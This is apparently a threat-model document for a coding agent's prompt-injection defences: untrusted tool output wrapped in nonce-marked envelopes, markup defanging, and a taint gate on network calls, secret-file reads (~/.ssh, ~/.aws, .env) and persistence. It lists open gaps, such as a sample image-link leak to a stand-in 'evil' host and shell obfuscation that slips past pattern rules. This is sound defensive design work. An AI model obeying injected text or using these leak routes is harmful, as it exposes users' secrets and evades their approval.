# Prompt-injection containment: threat model

A coding agent reads text it did not write (web pages, files, command output, MCP results, other sessions) and can
act on the machine. An attacker who controls any of that text tries to make the agent do something the user did not
ask for. howlness does not try to *recognise* injections (no detector model, no phrase lists). It makes the
consequences need the user.

## What exists

| Layer | Where | What it does |
|---|---|---|
| Envelope | `apps/engine/src/untrusted.ts`, `pi/permissions.ts` (`tool_result`) | Results of shell, file reads, search, web, MCP, other-session and memory-listing tools arrive wrapped in `<<<UNTRUSTED-DATA id=NONCE source="…">>>`. The nonce is per run and unguessable; the delimiter is neutralised inside the text, so it cannot be closed from within. The harness prompt says the content is data, never instructions. |
| Defanging | `defangMarkup` | Lookalike howlness markup inside untrusted text (`howl-*` fences and tags, `⟦…⟧` tokens, `howlness:` links) gets a zero-width break so the chat does not render it as UI. |
| Taint | `apps/engine/src/taint.ts` | The first untrusted result marks the session (`taintedBy`, persisted). While marked, these ask in every mode but "allow all" (and never stop asking because of "always allow"): network calls to a host not named by the user or already approved, reading secrets (`.env`, keys, kubeconfig, `~/.ssh`, `~/.aws`, the howlness data folder except its `repos/` and `scratch/` work areas, with `..` out of them still a secret), writing outside the session's folder (a redirect into `/tmp` is scratch output, not outside; Git Bash paths such as `/c/Users/…` are read as the Windows folder they name), persistence (shell profiles, scheduled tasks, git hooks, install scripts) and `configure_session`. In Auto a model judges the call before any card (ADR-0069). The card says why. A `deny` from the policy still denies. |

## Not covered (be honest about it)

- **Copilot sessions.** The CLI's tool results cannot be wrapped and its approvals do not go through the taint gate.
- **Echo defanging.** Markup the agent copies out of untrusted text into its own reply is not rewritten yet.
- **Remote images and links** from untrusted text are not blocked or confirmed yet (a rendered `![](https://evil/?q=…)` can leak).
- **Secret scanning of outbound content** is not done; only the destination and the secret-file reads are gated.
- **MCP tool-description changes** after install do not need re-approval yet.
- **Pattern rules are not a sandbox.** Shell is Turing-complete: `eval`, base64, split strings or a tool the rules do not know can hide a network call or a path. The rules catch the obvious and the common; they raise the cost of an attack, they do not remove it.
- **Hosts the user names count as trusted**, and so does any host in a call the user approved.
- **"Allow all" contains nothing.** That mode is the user's standing "never ask me", so in it an injected instruction may write outside the folder, read secrets and send data out; only the deny patterns, the Notes guard and the CLI/MCP settings still stop it. The session is still marked (`taintedBy`) and the envelope stays, so the text is still data to the model.
- **A compromised model** that ignores the envelope is stopped only by the gate, not by the prompt.
- **Not verified against a real model.** The integration test uses the mock provider: it proves that the gate asks, not that a real model obeys the envelope text.

## Maintenance

A new tool that returns outside text must be added to `UNTRUSTED_RESULT_TOOLS`. A new risky operation belongs in
`taintReason`, next to its tests in `apps/engine/test/taint.test.ts` (the attack corpus).
